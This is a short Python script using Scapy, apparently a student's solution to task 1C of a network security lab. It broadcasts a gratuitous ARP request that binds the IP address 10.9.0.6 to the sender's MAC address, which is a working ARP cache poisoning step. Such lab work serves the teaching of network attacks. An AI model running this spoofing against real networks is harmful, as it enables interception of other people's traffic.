#!/usr/bin/python3

from scapy.all import *

# TASK 1C
MY_MAC = get_if_hwaddr(conf.iface)
FAKE_IP = "10.9.0.6"

eth = Ether()
eth.dst = "ff:ff:ff:ff:ff:ff"
eth.src = MY_MAC

arp = ARP()
arp.psrc = FAKE_IP
arp.pdst = FAKE_IP
arp.hwsrc = MY_MAC
arp.hwdst = "ff:ff:ff:ff:ff:ff"
arp.op = 1

frame = eth / arp

sendp(frame)
print("TASK-1C Complete!!")
